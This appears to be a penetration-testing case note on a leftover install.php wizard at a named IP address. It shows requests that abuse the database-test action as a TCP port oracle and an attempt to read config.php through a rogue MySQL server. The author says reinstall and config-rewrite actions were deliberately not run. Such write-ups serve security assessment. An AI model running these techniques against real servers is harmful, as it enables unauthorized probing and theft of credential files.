# Case: leftover install.php (kefu system @ 206.238.42.117, 2026-10)

## Discovery
`GET /install.php` -> 200, 19 KB wizard, title 安装向导 · 在线客服系统.
Page JS: `var API = '/install.php'`, `fetch(API + '?action=' + action, {method:'POST'})`.
Verbs in JS: `save` (write config + test DB), `install` (create tables + set admin_pass).

## Working capability: arbitrary DB target = TCP oracle
```
POST /install.php?action=test {"host":"8.8.8.8","port":3306,...}
  -> {"ok":false,"msg":"原始错误：SQLSTATE[HY000] [2002] Connection timed out"}

POST /install.php?action=test {"host":"127.0.0.1","port":3306,...}
  -> {"ok":false,"msg":"账号或密码错误，或该账号没有访问当前库的权限…"}
```
Open vs timeout is distinguishable; the local credential error is generic, so it
is not a credential oracle. Pointing `host` at our own listener returned
`{"ok":true,"msg":"连接成功，数据库 kefu 已存在"}` — the app fully trusts a
spoofed MySQL server.

## Rogue MySQL attempt
`scripts/rogue_mysql.py 13306 /www/wwwroot/kefu/config.php` captured two
connections from the target. Auth packet showed user `kefu`, capability flags
`0x001BA285` (CLIENT_LOCAL_FILES set). After our OK packet the client sent a
single byte `0x01` (COM_QUIT) and closed: PDO only tested the connection and
never issued a query, so `0xFB + filename` was unreachable.

## Not executed (deliberate)
- `action=install`: UI warns "确定重新安装？所有已有数据将被清空且无法恢复" —
  would drop live chat data.
- `action=save`: rewrites config.php and repoints the live site at a new DB.
